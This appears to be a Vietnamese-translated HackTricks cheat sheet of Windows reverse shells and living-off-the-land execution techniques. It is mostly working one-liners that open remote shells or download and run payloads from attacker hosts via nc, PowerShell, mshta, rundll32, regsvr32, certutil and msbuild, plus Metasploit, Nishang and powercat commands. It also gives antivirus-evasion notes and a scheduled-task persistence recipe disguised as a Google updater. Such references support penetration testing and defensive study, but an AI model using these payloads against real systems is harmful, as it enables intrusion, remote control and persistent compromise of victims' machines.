# <span class="translation-source-anchor" id="shells---windows"></span>Shell - Windows

{{#include ../../banners/hacktricks-training.md}}

## LOLBAS

Trang [lolbas-project.github.io](https://lolbas-project.github.io/) dành cho Windows, cũng như [https://gtfobins.github.io/](https://gtfobins.github.io/) dành cho Linux.<sup>[[13]](#references)[[14]](#references)</sup>
Windows sử dụng mã thông báo truy cập và đặc quyền để bảo mật tiến trình, và Windows 11 cũng có lệnh `sudo` tùy chọn.<sup>[[11]](#references)[[12]](#references)</sup> Bạn nên biết **cách** một số **tệp nhị phân** có thể bị lợi dụng để thực hiện những hành động bất ngờ, chẳng hạn như **thực thi mã tùy ý**.<sup>[[13]](#references)</sup>

Các payload reverse shell Windows cơ bản được tổng hợp bên dưới cũng được ghi lại trong các cheat sheet của HighOn.Coffee và PayloadsAllTheThings; hãy điều chỉnh đường dẫn và trình thông dịch đã cài đặt cho mục tiêu.<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

nạn nhân

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

kẻ tấn công

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/) là một giải pháp thay thế Netcat có tính di động và bảo mật**. Công cụ này hoạt động trên các hệ thống giống Unix và Win32. Với các tính năng như mã hóa mạnh, thực thi chương trình, tùy chỉnh cổng nguồn và tự động kết nối lại liên tục, sbd cung cấp giải pháp linh hoạt cho giao tiếp TCP/IP. Người dùng Windows có thể dùng phiên bản sbd.exe từ bản phân phối Kali Linux làm giải pháp thay thế Netcat đáng tin cậy.<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

Kẻ tấn công (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

Nạn nhân

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## PowerShell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Tiến trình thực hiện cuộc gọi mạng: **powershell.exe**\
Payload được ghi vào đĩa: **KHÔNG** (_ít nhất là tôi không tìm thấy ở đâu bằng procmon !_).<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

Tiến trình thực hiện cuộc gọi mạng: **svchost.exe**\
Payload được ghi vào đĩa: **bộ nhớ đệm cục bộ của ứng dụng khách WebDAV**.<sup>[[5]](#references)</sup>

**Một dòng:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Tìm hiểu thêm về các shell PowerShell ở cuối tài liệu này**

## Mshta

- [Tại đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**Ví dụ về reverse shell hta-psh (dùng hta để tải xuống và thực thi backdoor PS)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**Bạn có thể dễ dàng tải xuống và thực thi một Koadic zombie bằng stager hta**.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>ví dụ hta

[**Tại đây**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f).<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**Tại đây**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17).<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Bị Defender phát hiện**

## **Rundll32**

[**Ví dụ DLL hello world**](https://github.com/carterjones/hello-world-dll)

- [Tại đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Bị Defender phát hiện**

**Rundll32 - sct**

Tái sử dụng scriptlet được trình bày trong phần [mshta - sct](#mshta-sct); phần chú thích ở đầu có chứa lệnh khởi chạy `rundll32.exe` tương ứng.<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [Tại đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Bị Defender phát hiện**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – xuất DLL tùy ý bằng đối số /i (kiểm soát truy cập và duy trì bám trụ)

Ngoài việc tải scriptlet từ xa (`scrobj.dll`), `regsvr32.exe` sẽ tải DLL cục bộ và gọi các hàm xuất `DllRegisterServer`/`DllUnregisterServer` của nó. Các trình tải tùy chỉnh thường xuyên lợi dụng cách này để thực thi mã tùy ý mà vẫn hòa lẫn vào một LOLBin đã được ký. Hai ghi chú về thủ đoạn được ghi nhận ngoài thực tế:<sup>[[6]](#references)</sup>

- Tham số kiểm soát: DLL sẽ thoát nếu không được truyền một tham số cụ thể qua `/i:<arg>`, ví dụ `/i:--type=renderer` để giả dạng tiến trình con renderer của Chromium. Cách này giảm nguy cơ thực thi vô tình và gây khó khăn cho sandbox.
- Duy trì hiện diện: lên lịch chạy `regsvr32` để chạy DLL ở chế độ im lặng với đặc quyền cao cùng tham số `/i` bắt buộc, ngụy trang thành tác vụ cập nhật:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

Xem thêm: biến thể ClickFix dùng clipboard để đưa nội dung vào PowerShell, chuẩn bị một trình tải JS rồi duy trì hiện diện về sau bằng `regsvr32`.<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**Từ đây**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1).<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**Bạn có thể tải xuống và thực thi zombie Koadic rất dễ dàng bằng stager regsvr**.<sup>[[3]](#references)</sup>

## Certutil

- [Từ đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

Tải xuống B64dll, giải mã rồi thực thi.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

Tải xuống B64exe, giải mã rồi thực thi.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Bị Defender phát hiện**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Bị Defender phát hiện**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

Tiến trình thực hiện cuộc gọi mạng: **svchost.exe**\
Payload được ghi vào đĩa: **bộ nhớ đệm cục bộ của ứng dụng khách WebDAV**.<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Bị Defender phát hiện**

## **MSIExec**

Kẻ tấn công

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**Đã phát hiện**

## **Wmic**

- [Từ đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

Tệp xsl mẫu [tại đây](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7).<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**Không bị phát hiện**

**Bạn có thể tải xuống và thực thi Koadic zombie rất dễ dàng bằng stager wmic**.<sup>[[3]](#references)</sup>

## Msbuild

- [Từ đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

Dự án này mô tả MSBuildShell như một máy chủ PowerShell có thể vượt qua danh sách cho phép ứng dụng và các hạn chế của `powershell.exe`, đồng thời cung cấp một shell tương tự PowerShell.<sup>[[16]](#references)</sup>\
Chỉ cần tải xuống và thực thi: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj).<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**Không bị phát hiện**

Một dự án C# độc hại cũng có thể chạy [mục tiêu ở thời điểm thiết kế của MSBuild khi được mở trong Visual Studio](../../desktop-application-security/visual-studio-project-msbuild-execution.md), trước khi bất kỳ ai gọi rõ ràng `MSBuild.exe` hoặc xây dựng dự án.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>Tác vụ .NET biên dịch sẵn

Thay vì nhúng C# nội tuyến vào dự án, hãy đăng ký một **DLL tác vụ biên dịch sẵn** bằng `UsingTask`.<sup>[[29]](#references)</sup> Lớp được tham chiếu phải triển khai `Microsoft.Build.Framework.ITask`, thường bằng cách kế thừa từ `Microsoft.Build.Utilities.Task` và ghi đè `Execute()`. Một DLL .NET bất kỳ là chưa đủ.<sup>[[30]](#references)</sup>

Netskope đã ghi lại tệp dự án sau (`NovosUpdater.csproj`) cùng với tệp thực thi MSBuild .NET Framework có chữ ký của Microsoft được đổi tên (`NovosUpdater.exe`) và DLL tác vụ của nó trong một thư mục mà người dùng có quyền ghi. Mục tiêu gọi tác vụ dựa trên DLL mà không cần phần thân `CodeTaskFactory` nội tuyến.<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

Lệnh gọi được ghi lại sử dụng tệp thực thi MSBuild đã đổi tên:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**Tải assembly:** `AssemblyFile` tương đối được phân giải dựa trên thư mục của tệp dự án hoặc tệp targets khai báo `UsingTask`, **không phải thư mục hiện tại của shell**. Chỉ đăng ký thôi thì chưa tải assembly. MSBuild tải assembly khi tác vụ được sử dụng lần đầu.<sup>[[29]](#references)</sup>

**Thời gian chạy và kiến trúc:** `Runtime="CLR4"` yêu cầu MSBuild của .NET Framework. Phiên bản .NET của MSBuild được `dotnet build` sử dụng không thể chạy các tác vụ `CLR4`. Nếu engine đang chạy không đáp ứng thời gian chạy hoặc kiến trúc được yêu cầu, MSBuild có thể sử dụng một tiến trình máy chủ tác vụ riêng thay vì thực thi tác vụ trong cùng tiến trình.<sup>[[29]](#references)</sup>

## **CSC**

Biên dịch mã C# trên máy của nạn nhân.<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

Bạn có thể tải xuống một reverse shell C# cơ bản tại đây: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**Không bị phát hiện**

## **Regasm/Regsvc**

- [Từ đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**Tôi chưa thử**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [Từ đây](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**Tôi chưa thử**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>Các shell PowerShell

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

Trong thư mục **Shells** có rất nhiều shell khác nhau. Để tải xuống và thực thi Invoke-_PowerShellTcp.ps1_ , hãy tạo bản sao tập lệnh rồi nối nội dung sau vào cuối tệp:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Khởi chạy máy chủ web để phục vụ tập lệnh, rồi thực thi tập lệnh trên máy của nạn nhân:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Defender chưa phát hiện đây là mã độc (tính đến ngày 04/03/2019).

**CẦN LÀM: Kiểm tra các shell Nishang khác**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

Tải xuống, khởi chạy máy chủ web, khởi động trình lắng nghe rồi thực thi trên máy của nạn nhân:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Defender chưa phát hiện đây là mã độc (tính đến ngày 04/03/2019).

**Các tùy chọn khác do powercat cung cấp:**

Shell bind, shell ngược (TCP, UDP, DNS), chuyển hướng cổng, tải lên/tải xuống, tạo tải trọng, phục vụ tệp...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

Tạo trình khởi chạy PowerShell, lưu vào tệp, rồi tải xuống và thực thi.<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**Bị phát hiện là mã độc**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

Dùng unicorn để tạo phiên bản PowerShell của cửa hậu Metasploit.<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

Khởi chạy msfconsole với tài nguyên đã tạo:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

Khởi chạy máy chủ web phục vụ tệp _powershell_attack.txt_ và thực thi trên máy nạn nhân:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**Được phát hiện là mã độc**

## <span class="translation-source-anchor" id="more"></span>Thêm

Bảng điều khiển PS [PS>Attack](https://github.com/jaredhaight/PSAttack) có tải sẵn một số mô-đun PS phục vụ tấn công (đã mã hóa)\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) bảng điều khiển PS có một số mô-đun PS phục vụ tấn công và khả năng phát hiện proxy (IEX).<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Bảng tra cứu shell ngược: PHP, ASP, Netcat, Bash & Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Gist trên GitHub của Arno0x](https://gist.github.com/Arno0x)
- [3] [Koadic – Khung điều khiển và chỉ huy COM](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [Bảng tham khảo nhanh về Reverse Shell - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [Các lệnh một dòng trên Windows để tải payload từ xa và thực thi mã tùy ý](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – Sau bức màn Pure: Từ RAT đến trình dựng rồi đến lập trình viên](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – Ví dụ thực thi ngược HTA (gist của Arno0x)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – Ví dụ scriptlet dùng mshta/rundll32 (gist của Arno0x)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Ví dụ scriptlet dùng Regsvr32 (gist của Arno0x)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
- [10] [wmic.xsl – Ví dụ biểu định kiểu XSL của WMIC (gist của Arno0x)](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7)
- [11] [Mã thông báo truy cập – Ứng dụng Win32 (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [12] [Sudo cho Windows (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/advanced-settings/sudo/)
- [13] [LOLBAS](https://lolbas-project.github.io/)
- [14] [GTFOBins](https://gtfobins.github.io/)
- [15] [sbd | Công cụ Kali Linux](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [Tùy chọn trình biên dịch – quy tắc tính năng ngôn ngữ (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [Tùy chọn trình biên dịch – tùy chọn đầu ra (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (kho lưu trữ đã lưu trữ)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Wiki Empire](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | Wiki Empire](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Chiến dịch Blinder Tunnel nhắm vào cơ sở hạ tầng Iraq](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn - Phần tử UsingTask (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn - Viết tác vụ cho MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs - Bên trong chuỗi mới của PavinLoader](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

